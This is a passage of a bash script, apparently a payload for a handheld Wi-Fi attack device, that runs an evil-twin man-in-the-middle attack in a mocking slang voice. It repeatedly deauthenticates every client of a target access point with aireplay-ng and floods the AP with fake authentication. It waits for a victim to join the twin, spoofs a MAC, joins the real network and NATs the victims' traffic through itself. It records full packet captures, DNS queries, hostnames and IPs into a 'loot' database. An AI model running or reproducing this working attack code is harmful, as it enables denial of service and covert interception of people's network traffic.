CLIENT_SCAN_SECS=6
CLIENT_SCAN_LONG=15
CLIENT_SCAN_INTERVAL=1
CLIENTS_FILE="$STATE_DIR/clients"
: > "$CLIENTS_FILE"

_initial="$(discover_clients)"
if [[ -n "$_initial" ]]; then
    printf '%s' "$_initial" > "$CLIENTS_FILE"
    LOG green "  caught $(printf '%s' "$_initial" | grep -c . ) device(s) living on the target -> $(printf '%s' "$_initial" | tr '\n' ' ')"
else
    LOG yellow "  no devices spotted yet - broadcast only til somebody pulls up"
fi

(
    while true; do
        sleep "$CLIENT_SCAN_INTERVAL"
        _found="$(discover_clients "$CLIENT_SCAN_LONG")"
        if [[ -n "$_found" ]]; then
            _before="$(grep -c . "$CLIENTS_FILE" 2>/dev/null)"; _before="${_before:-0}"
            { cat "$CLIENTS_FILE" 2>/dev/null; printf '%s' "$_found"; } \
                | grep -E '^([0-9a-f]{2}:){5}[0-9a-f]{2}$' | sort -u > "$CLIENTS_FILE.tmp"
            mv "$CLIENTS_FILE.tmp" "$CLIENTS_FILE"
            _after="$(grep -c . "$CLIENTS_FILE" 2>/dev/null)"; _after="${_after:-0}"
            if [[ "$_after" -gt "$_before" ]]; then
                LOG green "  new device spotted - now hitting $_after device(s): $(tr '\n' ' ' < "$CLIENTS_FILE")"
            fi
        fi
    done
) &
echo $! > "$CLIENT_SCAN_PID"

iw dev "$MON_IFACE" set channel "$TARGET_CHANNEL" 2>/dev/null

(
    while true; do
        while IFS= read -r _c; do
            [[ -n "$_c" ]] && aireplay-ng --deauth 3 -a "$TARGET_BSSID" -c "$_c" \
                --ignore-negative-one "$MON_IFACE" >/dev/null 2>&1
        done < "$CLIENTS_FILE"
        aireplay-ng --deauth 3 -a "$TARGET_BSSID" \
            --ignore-negative-one "$MON_IFACE" >/dev/null 2>&1
        date +%s > "$DEAUTH_BEAT"
        sleep "$DEAUTH_INTERVAL"
    done
) &
echo $! > "$DEAUTH_PID"

LOG "  deauth cannons live: unicast per device + broadcast on $TARGET_BSSID, ch $TARGET_CHANNEL, every ${DEAUTH_INTERVAL}s"
LOG "  + AP-flood: spamming fakeauth at $TARGET_BSSID w/ random MACs - clogging its table"

LOG cyan "=== waiting for somebody to take the bait (any button = bail) ==="
WAITED=0; GOT_CLIENT=0; ABORTED=0; LAST_MSG=""; VICTIM_MAC=""
while [[ "$WAITED" -lt "$MAX_WAIT" ]]; do
    NOW="$(iw dev "$AP_IFACE" station dump 2>/dev/null | grep -c '^Station')"
    if [[ "$NOW" -ge 1 ]]; then
        GOT_CLIENT=1
        VICTIM_MAC="$(iw dev "$AP_IFACE" station dump 2>/dev/null | awk '/^Station/{print $2; exit}')"
        stop_aggression
        art_caught
        ELAPSED=$(( $(date +%s) - SCRIPT_START_TS ))
        LOG green "  GOTCHA - $VICTIM_MAC pulled up on the twin, guns down (${ELAPSED}s)"
        VIBRATE
        break
    fi
    REMAIN=$((MAX_WAIT - WAITED))
    MSG="DoS active... ${REMAIN}s left"
    [[ "$MSG" != "$LAST_MSG" && $((WAITED % 15)) -eq 0 ]] && { LOG "  $MSG"; LAST_MSG="$MSG"; }
    wait_real_seconds 3; [[ "$WAIT_ABORTED" -eq 1 ]] && { ABORTED=1; break; }
    WAITED=$((WAITED + 3))
done

if [[ "$ABORTED" -eq 1 ]] || [[ "$GOT_CLIENT" -eq 0 ]]; then
    stop_deauth
fi
if [[ "$ABORTED" -eq 1 ]]; then
    LOG yellow "you called it - bailing"
    exit 0
fi

if [[ "$GOT_CLIENT" -eq 0 ]]; then
    ERROR_DIALOG "no client pulled up in ${MAX_WAIT}s.
twin was lit the whole time -
they just aint roam. get
closer or check the target's
actually online rn, bestie."
    exit 1
fi

is_valid_mac() {
    [[ "$1" =~ ^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$ ]]
}

derive_mac() {
    local m="$1" last
    last=$(( (0x${m##*:} + 1) & 0xff ))
    printf '%s:%02x' "${m%:*}" "$last"
}

uplink_up() {
    iw dev "$UPLINK_IF" info >/dev/null 2>&1 || \
        iw phy phy0 interface add "$UPLINK_IF" type managed 2>/dev/null

    for _p in $(pgrep -f "wpa_supplicant.*$UPLINK_IF" 2>/dev/null); do [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null; done
    for _p in $(pgrep -f "udhcpc.*$UPLINK_IF" 2>/dev/null); do [[ "$_p" != "$$" ]] && kill "$_p" 2>/dev/null; done
    ip addr flush dev "$UPLINK_IF" 2>/dev/null
    ip link set "$UPLINK_IF" down 2>/dev/null

    if is_valid_mac "$VICTIM_MAC"; then
        UPLINK_MAC="$(derive_mac "$VICTIM_MAC")"
        ip link set "$UPLINK_IF" address "$UPLINK_MAC" 2>/dev/null \
            && LOG "  turning in to a sussy baka: $UPLINK_MAC"
    fi
    ip link set "$UPLINK_IF" up 2>/dev/null

    if [[ "$TWIN_MODE" == "OPEN" ]]; then
        printf 'ctrl_interface=/var/run/wpa_supplicant\nnetwork={\n ssid="%s"\n bssid=%s\n key_mgmt=NONE\n scan_ssid=1\n}\n' \
            "$TARGET_SSID" "$TARGET_BSSID" > "$UPLINK_WPA_CONF"
    else
        printf 'ctrl_interface=/var/run/wpa_supplicant\nnetwork={\n ssid="%s"\n bssid=%s\n psk="%s"\n scan_ssid=1\n}\n' \
            "$TARGET_SSID" "$TARGET_BSSID" "$TARGET_PSK" > "$UPLINK_WPA_CONF"
    fi
    chmod 600 "$UPLINK_WPA_CONF"

    wpa_supplicant -B -i "$UPLINK_IF" -c "$UPLINK_WPA_CONF" -D nl80211 >/dev/null 2>&1
    pgrep -f "wpa_supplicant.*$UPLINK_IF" | head -1 > "$UPLINK_SUPPLICANT_PID"

    local i assoc=0
    for i in $(seq 1 15); do
        iw dev "$UPLINK_IF" link 2>/dev/null | grep -qi "Connected to" && { assoc=1; break; }
        sleep 1
    done
    [[ "$assoc" -eq 1 ]] || { LOG yellow "  uplink ghosted the real AP - capture only, mid"; return 1; }

    udhcpc -i "$UPLINK_IF" -p "$UPLINK_DHCP_PID" -t 8 -T 2 >/dev/null 2>&1 &
    local ip=""
    for i in $(seq 1 15); do
        ip="$(ip -4 addr show "$UPLINK_IF" 2>/dev/null | awk '/inet /{print $2}')"
        [[ -n "$ip" ]] && break
        sleep 1
    done
    [[ -n "$ip" ]] || { LOG yellow "  no lease off the real AP - capture only, mid"; return 1; }
    UPLINK_GW="$(ip route show dev "$UPLINK_IF" 2>/dev/null | awk '/via/{print $3; exit}')"
    UPLINK_IP="$ip"
    LOG green "  uplink locked: $ip via $UPLINK_GW - we literally them now fr"
    return 0
}

relay_nat() {
    sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1
    ip route add default via "$UPLINK_GW" dev "$UPLINK_IF" metric 20 2>/dev/null
    nft delete table inet "$NFT_TABLE" 2>/dev/null
    if nft -f - <<EOF 2>/dev/null
table inet $NFT_TABLE {
    chain postrouting {
        type nat hook postrouting priority srcnat; policy accept;
        oifname "$UPLINK_IF" masquerade
    }
    chain forward {
        type filter hook forward priority filter; policy accept;
        iifname "$BRIDGE" oifname "$UPLINK_IF" accept
        iifname "$UPLINK_IF" oifname "$BRIDGE" ct state established,related accept
    }
}
EOF
    then
        NAT_ACTIVE=1
        LOG green "  NAT live via $UPLINK_IF - their whole internet runs through us now"
    else
        LOG red "  NAT flopped - no internet for them, mid"
    fi
    kill -HUP "$(pidof dnsmasq)" 2>/dev/null
}

sqlq() { printf '%s' "$1" | sed "s/'/''/g"; }

db_init() {
    [[ "$SQLITE_AVAILABLE" -eq 1 ]] || return 0
    sqlite3 "$DB" <<SQL
CREATE TABLE IF NOT EXISTS session(start_ts INTEGER, ssid TEXT, real_bssid TEXT, uplink_ip TEXT);
CREATE TABLE IF NOT EXISTS clients(mac TEXT PRIMARY KEY, ip TEXT, hostname TEXT, first_seen INTEGER, last_seen INTEGER);
CREATE TABLE IF NOT EXISTS dns(ts INTEGER, client_ip TEXT, qname TEXT);
SQL
    sqlite3 "$DB" "INSERT INTO session VALUES($(date +%s),'$(sqlq "$TARGET_SSID")','$(sqlq "$TARGET_BSSID")','$(sqlq "$UPLINK_IP")');"
}

capture_start() {
    tcpdump -i "$BRIDGE" -U -s 0 -w "$PCAP" "not port $MIRROR_PORT" >/dev/null 2>&1 &
    echo $! > "$TCPDUMP_PID"
    LOG "  -> $PCAP"

    [[ "$SQLITE_AVAILABLE" -eq 1 ]] || return 0
    ( tcpdump -l -n -i "$BRIDGE" udp port 53 2>/dev/null | while read -r l; do
        case "$l" in
            *" A? "*|*" AAAA? "*)
                cip="$(printf '%s' "$l" | sed -n 's/.*IP \([0-9.]*\)\.[0-9]* >.*/\1/p')"
                q="$(printf '%s' "$l" | sed -n 's/.* A\{1,4\}? \([^ ]*\).*/\1/p' | sed 's/\.$//')"
                [[ -n "$q" ]] && sqlite3 "$DB" "INSERT INTO dns VALUES($(date +%s),'$(sqlq "$cip")','$(sqlq "$q")');" 2>/dev/null
                ;;
        esac
    done ) &
    echo $! > "$DNS_PID_FILE"
}

gather() {
    while true; do
        if [[ "$SQLITE_AVAILABLE" -eq 1 && -s "$DHCP_LEASES" ]]; then
            while read -r _ mac ipv host _; do
                [[ -n "$mac" ]] || continue
                sqlite3 "$DB" \
                    "INSERT INTO clients VALUES('$(sqlq "$mac")','$(sqlq "$ipv")','$(sqlq "$host")',$(date +%s),$(date +%s))
                     ON CONFLICT(mac) DO UPDATE SET ip='$(sqlq "$ipv")',hostname='$(sqlq "$host")',last_seen=$(date +%s);" 2>/dev/null
            done < "$DHCP_LEASES"
        fi
        sleep 15
    done
}

LOG cyan "=== going full MITM via $UPLINK_IF ==="
STAMP="$(date +%Y%m%d-%H%M%S)"
SAFE_SSID="${TARGET_SSID//[^A-Za-z0-9_-]/_}"
[[ -z "$SAFE_SSID" ]] && SAFE_SSID="twin"
DB="$LOOT_DIR/b3sk4r-${STAMP}-${SAFE_SSID}.db"
PCAP="$LOOT_DIR/b3sk4r-${STAMP}-${SAFE_SSID}.pcap"

if uplink_up; then
    relay_nat
    art_mitm
    MITM_TAG="MITM live, they trust us fr"
else
    LOG yellow "  no real uplink - capture only, theyre ghosted thru us"
    MITM_TAG="capture only, sniffin"
fi

(
    while true; do
        if [[ -s "$CLIENTS_FILE" ]]; then
            while IFS= read -r _cm; do
                [[ "$_cm" =~ ^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$ ]] || continue
                [[ -n "$UPLINK_MAC" && "$_cm" == "$UPLINK_MAC" ]] && continue
                aireplay-ng --deauth 2 -a "$TARGET_BSSID" -c "$_cm" \
                    --ignore-negative-one "$MON_IFACE" >/dev/null 2>&1
            done < "$CLIENTS_FILE"
        fi
        if [[ -n "$VICTIM_MAC" && "$VICTIM_MAC" != "$UPLINK_MAC" ]] \
           && ! grep -qiF "$VICTIM_MAC" "$CLIENTS_FILE" 2>/dev/null; then
            aireplay-ng --deauth 2 -a "$TARGET_BSSID" -c "$VICTIM_MAC" \
                --ignore-negative-one "$MON_IFACE" >/dev/null 2>&1
        fi
        sleep 4
    done
) &
echo $! > "$PIN_PID_FILE"
LOG green "  pinning every client on the list - real AP locked out, they all ride with us fr"

db_init
capture_start
( gather ) &
echo $! > "$GATHER_PID_FILE"

STATIONS="$(iw dev "$AP_IFACE" station dump 2>/dev/null | grep -c '^Station')"
LOG green "  relaying - $STATIONS device(s) on the twin, all their traffic is ours"
LOG "  press B when youre done to pack it up."
VIBRATE

SPIN='|/-'
HB=0
while true; do
    NOW="$(iw dev "$AP_IFACE" station dump 2>/dev/null | grep -c '^Station')"
    if iw dev "$UPLINK_IF" link 2>/dev/null | grep -qi "Connected to"; then
        TAG="$MITM_TAG"
    else
        TAG="uplink reconnecting"
    fi
    C="$(printf '%s' "$SPIN" | cut -c$(( (HB % 3) + 1 )))"
    LOG green "  $C $TAG  [$NOW on twin]"
    HB=$((HB + 1))
    sleep 3
done
